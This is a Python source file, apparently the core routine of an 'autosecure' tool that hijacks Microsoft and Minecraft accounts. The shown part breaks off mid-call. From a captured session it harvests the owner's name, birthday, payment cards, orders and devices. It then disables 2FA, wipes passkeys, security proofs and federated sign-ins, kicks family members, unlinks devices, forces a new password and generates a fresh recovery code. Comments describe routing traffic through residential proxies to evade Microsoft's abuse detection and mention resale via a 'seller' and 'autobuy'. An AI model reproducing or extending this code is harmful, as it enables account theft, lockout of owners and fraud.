from securing.utils.security.change_primary_alias import change_primary_alias
from securing.utils.security.get_security_mail import get_security_email
from securing.utils.security.add_authenticator import add_authenticator
from securing.utils.security.get_recovery_code import get_recovery_code
from securing.utils.security_information import security_information
from securing.utils.security.remove_services import remove_services
from securing.utils.security.remove_devices import remove_devices
from securing.utils.security.delete_aliases import delete_aliases
from securing.utils.security.remove_proof import remove_proof
from securing.utils.security.remove_fed_cred import remove_fed_cred
from securing.utils.security.leave_family import leave_family
from securing.utils.security.remove_zyger import remove_zyger
from securing.utils.security.remove_2fa import remove_2fa
from securing.utils.security.recovery import recover

from securing.utils.ogi.get_subscriptions import get_subscriptions
from securing.utils.ogi.get_owner_info import get_owner_info
from securing.utils.ogi.get_contacts import get_contacts
from securing.utils.ogi.get_devices import get_devices
from securing.utils.ogi.get_family import get_family
from securing.utils.ogi.get_cards import get_cards
from securing.utils.ogi.get_orders import get_orders

from securing.utils.cookies.get_cookies import get_cookies
from securing.utils.cookies.get_amrp import get_amrp
from securing.utils.cookies.get_amc import get_amc
from securing.utils.cookies.get_t import get_t
from securing.utils.cookies.safe_cookies import iter_cookies, has_cookie

from securing.utils.security.logout_all import logout_all
from securing.utils.security.extra_cleanup import (
    remove_store_content_devices,
    remove_payment_cards,
    update_billing_address_emails,
    update_xbox_contact_preferences,
)

from minecraft.get_profile import get_profile
from minecraft.get_ssid import get_ssid

from minecraft.get_namechange import get_username_info
from minecraft.get_method import get_method_details
from minecraft.get_capes import get_capes
from minecraft.get_xbl import get_xbl
from minecraft.retry import NoMinecraftEntitlement

from database.database import DBConnection
import asyncio
import httpx
import uuid
import json
import logging

log = logging.getLogger(__name__)

MC_CHECK_FAILED_LABEL = "Unknown (MC check failed)"


def _copy_cookies(src: httpx.AsyncClient) -> httpx.Cookies:
    """Copy auth cookies into a new jar (avoids sharing the proxied transport).

    Critically preserves ``__Host-MSAAUTH`` / ``__Secure-*`` host-only + Secure
    flags. A naive ``Cookies.set(..., domain=...)`` drop of ``secure`` causes
    Xbox sisu SSO to land on a login HTML page (no Location) → false MC-check fails.
    """
    from http.cookiejar import Cookie as JarCookie

    jar = httpx.Cookies()
    for c in iter_cookies(src):
        secure = bool(getattr(c, "secure", False)) or c.name.startswith(
            ("__Host-", "__Secure-")
        )
        domain = c.domain or ""
        # __Host- cookies must not carry a Domain attribute
        if c.name.startswith("__Host-"):
            domain = ""
            domain_specified = False
            domain_initial_dot = False
            secure = True
        else:
            domain_specified = bool(getattr(c, "domain_specified", bool(domain)))
            domain_initial_dot = domain.startswith(".") if domain else False
        try:
            jar.jar.set_cookie(
                JarCookie(
                    version=0,
                    name=c.name,
                    value=c.value,
                    port=None,
                    port_specified=False,
                    domain=domain,
                    domain_specified=domain_specified,
                    domain_initial_dot=domain_initial_dot,
                    path=c.path or "/",
                    path_specified=True,
                    secure=secure,
                    expires=getattr(c, "expires", None),
                    discard=True,
                    comment=None,
                    comment_url=None,
                    rest={"HttpOnly": None},
                    rfc2109=False,
                )
            )
        except Exception:
            try:
                jar.set(c.name, c.value, domain=domain or None, path=c.path or "/")
            except Exception:
                jar.set(c.name, c.value)
    return jar


async def _minecraft_sso_client(session: httpx.AsyncClient) -> httpx.AsyncClient:
    """Xbox/Minecraft SSO client.

    login.live.com / account.live.com stay on the same sticky residential proxy
    as login. Sending ``__Host-MSAAUTH`` from the VPS is what stamped
    208.84.101.140 on password-change mail and tripped account.live.com/Abuse.
    sisu.xboxlive.com often dies through residential HTTP CONNECT, so Xbox
    hosts go direct.
    """
    from securing.utils.proxy import LiveXboxSplitTransport, microsoft_proxy_url

    headers = {
        "User-Agent": session.headers.get(
            "User-Agent",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }
    kwargs = {
        "cookies": _copy_cookies(session),
        "headers": headers,
        "timeout": httpx.Timeout(45.0, connect=20.0),
        "follow_redirects": False,
        "http2": False,
        "trust_env": False,
    }
    proxy_url = microsoft_proxy_url(session)
    if not proxy_url:
        print("[!] - No proxy configured — XBL client is fully direct")
        return httpx.AsyncClient(proxy=None, **kwargs)

    print("[~] - XBL SSO: Live/account.live.com via sticky proxy, Xbox CDN direct")
    return httpx.AsyncClient(
        transport=LiveXboxSplitTransport(proxy_url),
        **kwargs,
    )


async def _check_minecraft(session: httpx.AsyncClient, account_info: dict) -> str:
    """Populate account_info['minecraft']. Returns outcome:
    'ok' | 'no_java' | 'no_mc' | 'transient'
    """
    print("[~] - Checking Minecraft Account")
    sec_email = (account_info.get("microsoft") or {}).get("security_email")
    if sec_email in (None, "", "Couldn't Change!", "Unknown", "N/A"):
        sec_email = None
    xbl_client = await _minecraft_sso_client(session)
    try:
        XBLResponse = await get_xbl(xbl_client, security_email=sec_email)
    finally:
        await xbl_client.aclose()

    if not XBLResponse:
        print("[x] - Failed to get XBL (network/auth race — NOT marking as no MC)")
        account_info["minecraft"]["name"] = MC_CHECK_FAILED_LABEL
        account_info["minecraft"]["method"] = "Unknown (MC check failed)"
        return "transient"

    print("[+] - Got XBL (Has Xbox Profile)")
    xbl = XBLResponse["xbl"]
    gtg = XBLResponse.get("gtg")
    if gtg:
        account_info["minecraft"]["gamertag"] = gtg

    try:
        ssid = await get_ssid(xbl)
    except NoMinecraftEntitlement as exc:
        print(f"[x] - No Minecraft entitlement from login_with_xbox ({exc})")
        account_info["minecraft"]["name"] = "No Minecraft"
        account_info["minecraft"]["method"] = "Not purchased"
        account_info["minecraft"]["SSID"] = False
        account_info["minecraft"]["entitlements"] = "no_entitlement"
        return "no_mc"

    if not ssid:
        # XBL worked but SSID failed — often rate-limit / auth race, not "no MC"
        print("[x] - Failed to get SSID (retryable — NOT marking as no MC)")
        if gtg:
            account_info["minecraft"]["name"] = f"{gtg} (MC check failed)"
        else:
            account_info["minecraft"]["name"] = MC_CHECK_FAILED_LABEL
        account_info["minecraft"]["method"] = "Unknown (MC check failed)"
        return "transient"

    print("[+] - Got SSID (Minecraft access token)")
    account_info["minecraft"]["SSID"] = ssid
    from securing.utils.proxy import microsoft_proxy_url

    mc_proxy_url = microsoft_proxy_url(session)

    # Ownership type from game_minecraft entitlement source (PURCHASE vs GAMEPASS)
    entitlements = await get_method_details(ssid, proxy_url=mc_proxy_url)
    method = entitlements.get("method")
    account_info["minecraft"]["entitlements"] = entitlements.get("items_summary") or []
    account_info["minecraft"]["entitlement_source"] = entitlements.get(
        "game_minecraft_source"
    ) or entitlements.get("product_minecraft_source")
    if method:
        account_info["minecraft"]["method"] = method
        src = account_info["minecraft"]["entitlement_source"] or "?"
        print(
            f"[+] - Ownership via entitlements: {method} "
            f"(game_minecraft source={src}, endpoint={entitlements.get('endpoint')})"
        )
        if entitlements.get("items_summary"):
            print(f"    items: {', '.join(str(x) for x in entitlements['items_summary'][:12])}")
    else:
        # SSID worked but no game_minecraft / product_minecraft with known source
        if entitlements.get("owns_minecraft") is False:
            account_info["minecraft"]["method"] = "Not purchased"
            print("[x] - Entitlements: no game_minecraft ownership")
        else:
            print("[!] - Entitlements inconclusive — leaving method unset")

    try:
        capes = await get_capes(ssid, proxy_url=mc_proxy_url)
    except Exception:
        capes = []
    if capes:
        account_info["minecraft"]["capes"] = ", ".join(
            i.get("alias", i.get("id", "Unknown")) for i in capes
        )
        print("[+] - Got capes")
    else:
        account_info["minecraft"]["capes"] = "No capes"

    profile = await get_profile(ssid, proxy_url=mc_proxy_url)
    if profile and profile.get("name"):
        print("[+] - Got profile (Has Minecraft Java)")
        account_info["minecraft"]["name"] = profile["name"]
        if profile.get("uuid"):
            account_info["minecraft"]["uuid"] = profile["uuid"]

        try:
            usernameInfo = await get_username_info(ssid, proxy_url=mc_proxy_url)
        except Exception:
            usernameInfo = False
        if not usernameInfo:
            account_info["minecraft"]["uchange"] = "Yes"
        else:
            account_info["minecraft"]["uchange"] = f"Changeable in {usernameInfo} days"
    else:
        print("[x] - No Java profile (Bedrock/Game Pass only / never launched)")
        account_info["minecraft"]["name"] = f"{gtg} (No Java)" if gtg else "Owned — No Java Profile"
        account_info["minecraft"]["uchange"] = "N/A"
        profile = None

    return "ok" if profile else "no_java"


def _usable_email(value: str | None) -> str | None:
    text = str(value or "").strip()
    if not text or "@" not in text:
        return None
    if text in ("Couldn't Change!", "Unknown", "N/A", "?", "Failed to Get"):
        return None
    return text


def _proof_email(ms: dict, *, our_domain: str = "") -> str | None:
    """Email we can use for SA / OTP. Prefer our inbox; else login Gmail."""
    our = (our_domain or "").lower().strip()
    candidates = []
    for key in ("security_email", "login_security_email", "email", "original_email"):
        val = _usable_email(ms.get(key))
        if val:
            candidates.append(val)
    if our:
        for val in candidates:
            if val.lower().endswith(f"@{our}"):
                return val
    return candidates[0] if candidates else None


def _can_read_inbox(email: str | None, our_domain: str) -> bool:
    val = _usable_email(email)
    if not val:
        return False
    if our_domain and val.lower().endswith(f"@{our_domain.lower().strip()}"):
        return True
    try:
        from securing.utils.cookies.get_email_code import has_otp_provider

        return has_otp_provider(val)
    except Exception:
        return False


def _password_unset(value: str | None) -> bool:
    text = str(value or "").strip()
    return (not text) or text in ("Couldn't Change!", "Unknown", "N/A", "?", "Failed")


def _is_autosecure_sunny_primary(email: str | None) -> bool:
    """True if primary is already an autosecure-generated sunny*@outlook.com."""
    text = str(email or "").strip().lower()
    if "@" not in text:
        return False
    local, _, domain = text.partition("@")
    if domain != "outlook.com":
        return False
    # Current generator: sunny{12 hex}. Also accept legacy sunnymeow.* presets.
    return local.startswith("sunny")


async def secure(
    session: httpx.AsyncClient,
    command: bool,
    recovery: bool,
    account_info: dict,
    embed_verify: bool = False,
    requested_primary_alias: str | None = None,
    on_progress=None,
):
    # Main file where all processes to securing the account occur

    # To auto update if you edit the config via command
    config = json.load(open("config/config.json", "r"))
    replace_alias = config["autosecure"]["replace_main_alias"] or bool(requested_primary_alias)
    enable_2fa = config["autosecure"].get("enable_2fa", False)
    require_2fa = config["autosecure"].get("require_2fa", True)
    minecon = config["autosecure"]["minecon_mode"] and not command
    domain = config["domain"]
    ms_state = account_info.setdefault("microsoft", {})
    secure_log = ms_state.setdefault("secure_log", {})
    prev_info = secure_log.setdefault("previous", {})
    if not prev_info.get("login_email"):
        prev_info["login_email"] = (
            ms_state.get("original_email")
            or ms_state.get("email")
            or ""
        )

    def _progress(message: str) -> None:
        if on_progress is not None:
            try:
                on_progress(message)
            except Exception:
                logging.exception("secure progress callback failed")
    _progress("Checking Microsoft account tokens…")

    async def _warm_amc_session_if_missing() -> None:
        try:
            ready = has_cookie(session, "AMCSecAuth")
        except Exception:
            ready = True
        if ready:
            return
        _progress("Completing Microsoft sign-in verification…")
        from securing.utils.security.browser_alias import (
            browser_warm_amc_session,
        )

        ms_now = account_info.get("microsoft") or {}
        pwd = str(ms_now.get("password") or "").strip()
        pwd = (
            pwd
            if pwd and pwd not in ("Couldn't Change!", "Unknown", "Failed")
            else None
        )
        ts = str(ms_now.get("auth_secret") or "").strip()
        ts = (
            ts
            if ts
            and ts
            not in ("Disabled", "Failed", "Unknown", "Couldn't Change!")
            else None
        )
        sec = str(ms_now.get("security_email") or "").strip()
        sec = (
            sec
            if sec and "@" in sec and sec != "Couldn't Change!"
            else None
        )
        acct = (
            str(
                ms_now.get("email")
                or ms_state.get("email")
                or main_email
                or ""
            ).strip()
            or None
        )
        warmed = await browser_warm_amc_session(
            session,
            password=pwd,
            totp_secret=ts,
            account_email=acct,
            security_email=sec,
        )
        if not warmed:
            if getattr(session, "_amc_auth_rate_limited", False):
                raise RuntimeError(
                    "Microsoft temporarily rate-limited sign-in attempts "
                    "(80041002 — too many repeated attempts). Wait a few "
                    "minutes, then retry."
                )
            raise RuntimeError(
                "Could not complete Microsoft account sign-in verification. "
                "Retry the flow."
            )

    # Token needed to make API requests for the account
    try:
        await _warm_amc_session_if_missing()
        verification_tokens = await get_amc(session)
    except Exception as exc:
        from securing.utils.proxy import format_exception_reason

        detail = format_exception_reason(exc)
        log.exception("get_amc failed: %s", detail)
        print(f"[X] - get_amc failed: {detail}")
        raise

    apicanary = await get_cookies(session)
    if not apicanary:
        print("[!] - No apiCanary from password/reset — will retry later for SA ops")
        log.warning("get_cookies returned no apiCanary — continuing into MC check")

    t = None
    try:
        t = await get_t(session)
        if t:
            await get_amrp(session, t)
            print(f"[+] - Got T / AMRP")
        else:
            print("[!] - No classic login t token (already signed in) — skipping AMRP")
    except Exception as exc:
        log.warning("get_t/amrp failed — continuing with existing session: %s", exc)
        print(f"[!] - get_t/AMRP skipped ({exc.__class__.__name__}) — continuing")


    # Minecraft checking — retry when XBL/SSID fail (rate limit / parse race).
    # Never label transient failures as "No Minecraft" — that was a false negative
    # when VaultProxies killed sisu.xboxlive.com connections.
    # CatB overprotective during sisu is completed via security-email OTP.
    mc_attempts = 6
    _progress("Checking Minecraft profile and account details…")
    for attempt in range(1, mc_attempts + 1):
        outcome = await _check_minecraft(session, account_info)
        if outcome != "transient":
            break
        if attempt < mc_attempts:
            # Fixed short gap — old 10s×attempt (capped 45s) burned ~2.5min on
            # proxy/XBL races that usually clear on the next try within seconds.
            delay = 5.0
            print(f"[~] - MC check inconclusive (attempt {attempt}/{mc_attempts}), retrying in {delay:.0f}s...")
            log.warning("MC check transient failure attempt %s/%s — sleeping %.1fs", attempt, mc_attempts, delay)
            await asyncio.sleep(delay)
        else:
            print(f"[x] - MC check still failed after retries — keeping '{account_info['minecraft'].get('name')}'")
            if account_info["minecraft"].get("name") in (None, "", "No Minecraft"):
                account_info["minecraft"]["name"] = MC_CHECK_FAILED_LABEL
            if account_info["minecraft"].get("method") in (None, "", "Not purchased"):
                account_info["minecraft"]["method"] = "Unknown (MC check failed)"
            log.error(
                "MC check failed after %s attempts for %s (gamertag=%s) — NOT confirming no MC",
                mc_attempts,
                account_info.get("microsoft", {}).get("email"),
                account_info["minecraft"].get("gamertag"),
            )

    _mc = account_info.get("minecraft") or {}
    _progress(
        f"Minecraft: {_mc.get('name') or 'No Minecraft'} "
        f"({_mc.get('method') or 'unknown'})"
    )

    if embed_verify:
        from securing.account_filters import is_embed_verify_no_minecraft

        if is_embed_verify_no_minecraft(account_info):
            print(
                "[!] - Embed verify: no Minecraft Java — "
                "stopping before credential change"
            )
            log.info(
                "embed verify no Minecraft Java for %s (name=%s method=%s)",
                account_info.get("microsoft", {}).get("email"),
                account_info.get("minecraft", {}).get("name"),
                account_info.get("minecraft", {}).get("method"),
            )
            account_info["embed_no_minecraft"] = True
            return account_info

    # Refresh canary after MC / SSO elevation (password/reset may work now)
    if not apicanary:
        apicanary = await get_cookies(session)
        if apicanary:
            print("[+] - Got apiCanary after MC check")

    # Gets account info via microsofts API
    _progress("Reading subscriptions, family, devices, and profile…")
    subscriptions = await get_subscriptions(session, verification_tokens["home"])
    family = await get_family(session, verification_tokens["home"])
    devices = await get_devices(session, verification_tokens["home"])
    cards = await get_cards(session, verification_tokens["home"])
    contacts = await get_contacts(session, verification_tokens["home"])
    try:
        orders = await get_orders(session, verification_tokens.get("home"))
    except Exception as exc:
        log.warning("get_orders soft-fail: %s", exc)
        orders = []

    owner_info = await get_owner_info(session, verification_tokens["profile"])
    if not isinstance(owner_info, dict):
        owner_info = {}
    # Profile API often 401s when MSAL silent bridge never finishes — JWT still
    # has given_name / family_name / birthdate / ctry (dona-era accounts too).
    if not owner_info.get("firstName") and not owner_info.get("signInEmail"):
        from securing.utils.ogi.owner_from_jwt import owner_info_from_amc_jwt

        jwt_info = owner_info_from_amc_jwt(session)
        if jwt_info:
            owner_info = {**jwt_info, **{k: v for k, v in owner_info.items() if v}}
    if not isinstance(contacts, dict):
        contacts = {}
    if not isinstance(family, dict):
        family = {}
    if not isinstance(devices, dict):
        devices = {}
    if not isinstance(cards, dict):
        cards = {}
    if not isinstance(subscriptions, dict):
        subscriptions = {}

    # Organizer-in-family is not the child Family-Locked login interrupt.
    # Kick other members first (last-admin), then leave so autobuy doesn't reject.
    try:
        left = await leave_family(
            session,
            home_token=verification_tokens.get("home"),
        )
        if isinstance(left, dict):
            kicked = int(left.get("kicked") or 0)
            did_leave = bool(left.get("left"))
            account_info["microsoft"]["family_leave"] = {
                "kicked": kicked,
                "left": did_leave,
                "error": left.get("error"),
            }
            remaining = left.get("remaining")
            if left.get("attempted") and isinstance(remaining, list):
                family = {**family, "members": remaining}
            if kicked or did_leave:
                _progress(
                    f"Family: kicked {kicked} member(s), left family: "
                    f"{'yes' if did_leave else 'no'}"
                )
            elif left.get("attempted"):
                _progress("Family: no removable members found")
    except Exception as exc:
        log.warning("leave_family soft-fail: %s", exc)
        print(f"[!] - leave_family skipped ({exc.__class__.__name__})")

    print("[+] - Got DOB (Subscriptions, Family, Devices, Card...)")
    account_info["microsoft"]["firstName"] = owner_info.get("firstName") or "Failed to Get"
    account_info["microsoft"]["lastName"] = owner_info.get("lastName") or "Failed to Get"
    account_info["microsoft"]["fullName"] = owner_info.get("fullName") or "Failed to Get"
    account_info["microsoft"]["region"] = owner_info.get("region") or "Failed to Get"
    account_info["microsoft"]["birthday"] = owner_info.get("birthday") or "Failed to Get"
    account_info["microsoft"]["language"] = owner_info.get("msaDisplayLanguage") or "Failed to Get"
    created_info = {}
    try:
        from securing.utils.ogi.account_created import resolve_account_created

        created_info = await resolve_account_created(
            session, orders, tokens=verification_tokens
        )
    except Exception as exc:
        log.warning("account_created resolve failed: %s", exc)
        created_info = {}
    account_info["microsoft"]["account_created"] = created_info.get("value") or ""
    account_info["microsoft"]["account_created_source"] = created_info.get("source")
    account_info["microsoft"]["account_created_confidence"] = created_info.get("confidence")
    account_info["microsoft"]["account_created_is_exact"] = created_info.get("is_exact")
    if created_info:
        secure_log.setdefault("summary", {}).update(
            {
                "account_created_source": created_info.get("source"),
                "account_created_confidence": created_info.get("confidence"),
                "account_created_is_exact": created_info.get("is_exact"),
            }
        )
    account_info["microsoft"]["phones"] = (
        (contacts.get("msaPhones") or []) + (contacts.get("mmxPhones") or [])
    )

    account_info["microsoft"]["family"] = family.get("members") or family.get("Members") or []
    account_info["microsoft"]["devices"] = devices.get("devices") or []
    account_info["microsoft"]["cards"] = cards.get("paymentInstruments") or []
    account_info["microsoft"]["orders"] = orders if isinstance(orders, list) else []
    account_info["microsoft"]["subscriptions"] = {
        "active":     subscriptions.get("active") or [],
        "canceled":   subscriptions.get("canceled") or [],
        "commercial": subscriptions.get("commercial") or [],
    }
    _subs = account_info["microsoft"]["subscriptions"]
    _progress(f"Purchase history: found {len(account_info['microsoft']['orders'])} transaction(s)")
    _progress(
        "Purchases/subscriptions recorded: "
        f"{len(_subs['active'])} active, {len(_subs['canceled'])} canceled, "
        f"{len(_subs['commercial'])} commercial "
        f"(total {len(_subs['active']) + len(_subs['canceled']) + len(_subs['commercial'])})"
    )
    _progress(
        f"Payment cards: found {len(account_info['microsoft']['cards'])} "
        "(recorded in account details)"
    )
    
    await get_amrp(session, t) if t else None
    if t:
        print(f"[+] - Got AMRP")

    _progress("Preparing recovery code and 2FA settings…")
    # 2FA
    if apicanary:
        disabled_2fa = await remove_2fa(session, apicanary)
        _progress(f"2FA: {'disabled' if disabled_2fa else 'not present or not disabled'}")
    else:
        print("[!] - Skipping remove_2fa (no apiCanary)")
        log.warning("skipping remove_2fa — no apiCanary")
        _progress("2FA: skipped (no apiCanary)")

    ms = account_info.get("microsoft") or {}
    existing_recovery = ms.get("recovery_code")
    has_recovery = bool(
        existing_recovery and existing_recovery not in ("Couldn't Change!", "Failed to generate")
    )
    # Prefer previously-secured password for i5600 MFA (seller TOTP pwd is often stale).
    i5600_password = ms.get("secured_password") or ms.get("password")

    security_parameters = None
    try:
        # After recover we already have password + recovery. Skip proofs OTP only when
        # we are NOT changing primary alias — names/manage needs SA elevation (i5600).
        # Already-sunny re-secures: skip i5600 entirely (MS rejects GOTC with 203/204).
        already_sunny = _is_autosecure_sunny_primary(ms.get("email"))
        skip_i5600 = has_recovery and (not replace_alias or already_sunny)
        proof_for_otp = _proof_email(ms, our_domain=domain)
        # Never send Gmail / login-as-proof into GetOneTimeCode — we cannot read it.
        sec_for_proofs = proof_for_otp if _can_read_inbox(proof_for_otp, domain) else None
        if not sec_for_proofs and _password_unset(i5600_password):
            skip_i5600 = True
        security_parameters = json.loads(
            await security_information(
                session,
                security_email=sec_for_proofs,
                account_email=ms.get("email") or ms.get("original_email"),
                password=i5600_password,
                skip_i5600_otp=skip_i5600,
            )
        )
    except RuntimeError as exc:
        # i5600 "Help us protect" often blocks proofs/Manage after recover already
        # succeeded — or on re-secure when GetOneTimeCode returns 203/204.
        # Soft-continue when we have a recovery code so RecoverUser can still run.
        msg = str(exc)
        abuse_blocked = (
            "Abuse" in msg
            or "unusual-activity" in msg.lower()
            or "unusual activity" in msg.lower()
        )
        i5600_blocked = (
            "could not find var t0" in msg
            or "Help-us-protect" in msg
            or "i5600" in msg
            or "proofs page" in msg
        )
        passwordless = _password_unset(ms.get("password")) and not has_recovery
        if abuse_blocked or (has_recovery and i5600_blocked) or (
            passwordless and i5600_blocked
        ):
            log.warning(
                "security_information soft-skip after recover for %s: %s",
                ms.get("email"),
                msg[:300],
            )
            print(
                "[!] - Proofs page blocked "
                f"({'Abuse lock' if abuse_blocked else 'i5600 MFA'}) — "
                "continuing without proofs/Manage t0"
            )
            security_parameters = None
        else:
            raise

    main_email = None
    if security_parameters:
        main_email = security_parameters.get("email") or account_info["microsoft"].get("email")
    else:
        main_email = account_info["microsoft"].get("email")
    # Seed primary immediately so partial failures still show the real address
    if main_email and main_email != "Couldn't Change!":
        account_info["microsoft"]["email"] = main_email
        # Freeze seller-visible address before any primary alias replace
        if not account_info["microsoft"].get("original_email"):
            account_info["microsoft"]["original_email"] = main_email
    print(f"[+] - Got Security Parameters (primary={account_info['microsoft']['email']})")

    encryptedNetID = None
    if security_parameters:
        try:
            encryptedNetID = security_parameters["WLXAccount"]["manageProofs"]["encryptedNetId"]
        except (KeyError, TypeError):
            encryptedNetID = None
        if not encryptedNetID:
            from securing.utils.security.change_password import _walk_encrypted_net_id

            encryptedNetID = _walk_encrypted_net_id(security_parameters)
        if not encryptedNetID:
            log.warning("security_parameters missing manageProofs.encryptedNetId")

    if recovery or not has_recovery:
        generated_code = None
        if encryptedNetID:
            generated_code = await get_recovery_code(
                session,
                apicanary,
                encryptedNetID
            )
        if generated_code:
            recovery_code = generated_code
        elif has_recovery:
            recovery_code = existing_recovery
        else:
            recovery_code = "Failed to generate"
            print("[X] - Failed to generate recovery code")
    else:
        recovery_code = existing_recovery
        print(f"[+] - Keeping existing recovery code from recovery flow")

    print(f"[+] - Got Recovery Code | {recovery_code}")

    # Passwordless Gmail / NOPASSWORD: RecoverUser never runs without an RC,
    # and names/manage has no canary until a password exists. Add one from
    # manage addPassword.postTicket while the OTP login session is still live.
    ms_now = account_info.get("microsoft") or {}
    if (
        not minecon
        and _password_unset(ms_now.get("password"))
        and (
            not recovery_code
            or recovery_code in ("Couldn't Change!", "Failed to generate")
        )
    ):
        from securing.utils.security.change_password import (
            add_password_passwordless,
            _walk_encrypted_net_id,
        )
        from securing.utils.security.password_gen import generate_ms_password

        new_pwd = generate_ms_password(14)
        print("[~] - No recovery code / password — trying passwordless AddPassword")
        try:
            added = await add_password_passwordless(
                session,
                new_pwd,
                security_parameters=security_parameters,
            )
        except Exception:
            log.exception("add_password_passwordless crashed")
            added = False
        if added:
            account_info["microsoft"]["password"] = new_pwd
            print("[+] - Password added on passwordless account")
            if not encryptedNetID:
                try:
                    import re as _re

                    manage = await session.get(
                        "https://account.live.com/proofs/Manage",
                        headers={"host": "account.live.com"},
                        follow_redirects=True,
                    )
                    t0_m = _re.search(
                        r"var\s+t0\s*=\s*(\{.+?\});", manage.text or "", _re.S
                    )
                    if t0_m:
                        encryptedNetID = _walk_encrypted_net_id(
                            json.loads(t0_m.group(1))
                        )
                except Exception:
                    log.warning("encryptedNetId refresh after AddPassword failed", exc_info=True)
            if encryptedNetID and apicanary:
                try:
                    generated_code = await get_recovery_code(
                        session, apicanary, encryptedNetID
                    )
                    if generated_code:
                        recovery_code = generated_code
                        account_info["microsoft"]["recovery_code"] = recovery_code
                        print(f"[+] - Recovery code after AddPassword | {recovery_code}")
                except Exception:
                    log.warning("get_recovery_code after AddPassword failed", exc_info=True)
        else:
            proof = _proof_email(ms_now, our_domain=domain)
            if _can_read_inbox(proof, domain):
                from securing.utils.security.force_password import force_password_via_otp

                print("[~] - AddPassword missed — OTP ResetPassword via our inbox")
                forced, ok = await force_password_via_otp(
                    email=str(ms_now.get("email") or main_email or ""),
                    security_email=proof,
                    preferred_password=new_pwd,
                    session=session,
                )
                if ok:
                    account_info["microsoft"]["password"] = forced
                    print("[+] - Password set via security-email OTP")

    if minecon:
        account_info["microsoft"]["email"] = main_email or account_info["microsoft"]["email"]
        account_info["microsoft"]["password"] = "Unknown"
        account_info["microsoft"]["recovery_code"] = recovery_code

        # Get security mail
        security_email = await get_security_email(session)
        account_info["microsoft"]["security_email"] = security_email
        print(f"[+] - Got Security Email | {security_email}")
    else:
        account_info["microsoft"]["recovery_code"] = recovery_code

    if not minecon:

        _progress("Removing passkeys, security proofs, and third-party sign-ins…")
        # Pass Keys / Windows Hello / FedCred (Samsung+Apple sign-in) / proofs
        if apicanary:
            hello_ok = await remove_zyger(session, apicanary)
            account_info["microsoft"]["windows_hello_reset"] = bool(hello_ok)
            _progress(
                "Windows Hello reset on all devices"
                if hello_ok
                else "Windows Hello reset: failed"
            )
            # Sign in with Samsung/Apple/Google/… — RemoveFedCred, not DeleteProof
            try:
                fed = await remove_fed_cred(session, apicanary)
                if isinstance(fed, dict):
                    account_info["microsoft"]["fed_cred_removed"] = fed.get("removed") or []
                    _detected = fed.get("detected") or []
                    _removed = fed.get("removed") or []
                    _failed = fed.get("failed") or []
                    secure_log.setdefault("removed", {})["federated_signins"] = _removed
                    if _failed:
                        secure_log.setdefault("failed", {})["federated_signins"] = _failed
                    if _detected:
                        _progress(
                            f"Federated sign-ins: found {len(_detected)} — "
                            f"removed {len(_removed)}"
                            + (f", failed {len(_failed)}" if _failed else "")
                        )
                    else:
                        _progress("Federated sign-ins: none found")
            except Exception as exc:
                log.warning("remove_fed_cred soft-fail: %s", exc)
                print(f"[!] - remove_fed_cred skipped ({exc.__class__.__name__})")
                _progress(f"Federated sign-ins: check failed ({exc.__class__.__name__})")
            # Wipe foreign proofs / passkeys (iCloud Keychain, Samsung Pass,
            # Google Password Manager via RemovePasskey) / auth apps —
            # keep OUR recovery security email.
            keep_sec = (account_info.get("microsoft") or {}).get("security_email")
            wipe = await remove_proof(
                session,
                apicanary,
                keep_security_email=keep_sec,
                keep_domain=domain,
            )
            if isinstance(wipe, dict):
                account_info["microsoft"]["has_sms_proof"] = bool(
                    wipe.get("has_sms_proof")
                )
                account_info["microsoft"]["passkeys_removed"] = int(
                    wipe.get("passkeys_removed") or 0
                )
                secure_log.setdefault("removed", {})["security_proofs"] = (
                    wipe.get("removed_labels") or []
                )
                secure_log.setdefault("summary", {})["proofs_deleted"] = int(
                    wipe.get("deleted") or 0
                )
                secure_log.setdefault("summary", {})["passkeys_removed"] = int(
                    wipe.get("passkeys_removed") or 0
                )
                secure_log.setdefault("summary", {})["fido_removed"] = int(
                    wipe.get("fido_removed") or 0
                )
                secure_log.setdefault("summary", {})["has_sms_proof"] = bool(
                    wipe.get("has_sms_proof")
                )
                _progress(
                    f"Security proofs/keys: removed {int(wipe.get('deleted') or 0)} "
                    f"(passkeys {int(wipe.get('passkeys_removed') or 0)}, "
                    f"FIDO {int(wipe.get('fido_removed') or 0)}), "
                    f"kept {int(wipe.get('kept') or 0)} security email(s)"
                )
                if wipe.get("saw_sms"):
                    _progress(
                        "SMS/phone proof: found — remaining: "
                        f"{'yes' if wipe.get('has_sms_proof') else 'no'}"
                    )
                else:
                    _progress("SMS/phone proof: none found")
            else:
                account_info["microsoft"]["has_sms_proof"] = False
                _progress("Security proofs: removal result unavailable")
        else:
            print("[!] - Skipping remove_zyger/remove_fed_cred/remove_proof (no apiCanary)")
            account_info["microsoft"]["has_sms_proof"] = None

        _progress("Removing launcher connections and Microsoft devices…")
        # Third Party Launchers (Minecraft, Prism)
        try:
            _ms_svc = account_info.get("microsoft") or {}
            svc_result = await remove_services(
                session,
                on_progress=on_progress,
                password=(
                    str(_ms_svc.get("password") or "").strip() or None
                ),
                totp_secret=(
                    str(_ms_svc.get("auth_secret") or "").strip() or None
                ),
                account_email=(
                    str(_ms_svc.get("email") or main_email or "").strip() or None
                ),
                security_email=(
                    str(_ms_svc.get("security_email") or "").strip() or None
                ),
            )
            account_info["microsoft"]["app_accesses_removed"] = (
                (svc_result or {}).get("removed") or []
            )
            secure_log.setdefault("removed", {})["app_accesses"] = (
                (svc_result or {}).get("removed") or []
            )
        except Exception as exc:
            log.warning("remove_services soft-fail: %s", exc)
            print(f"[!] - remove_services skipped ({exc.__class__.__name__})")
            _progress(f"App accesses: removal failed ({exc.__class__.__name__})")

        # Remove Microsoft Devices
        try:
            dev_result = await remove_devices(
                session,
                verification_tokens["devices"],
                devices,
                on_progress=on_progress,
            )
            account_info["microsoft"]["devices_unlinked"] = (
                (dev_result or {}).get("removed") or []
            )
            secure_log.setdefault("removed", {})["devices"] = (
                (dev_result or {}).get("removed") or []
            )
        except Exception as exc:
            log.warning("remove_devices soft-fail: %s", exc)
            print(f"[!] - remove_devices skipped ({exc.__class__.__name__})")
            _progress(f"Devices: unlink failed ({exc.__class__.__name__})")

        # Microsoft Store content-device list (/devices/content)
        try:
            _progress("Removing Microsoft Store content devices…")
            content_result = await remove_store_content_devices(
                session,
                verification_tokens.get("devices"),
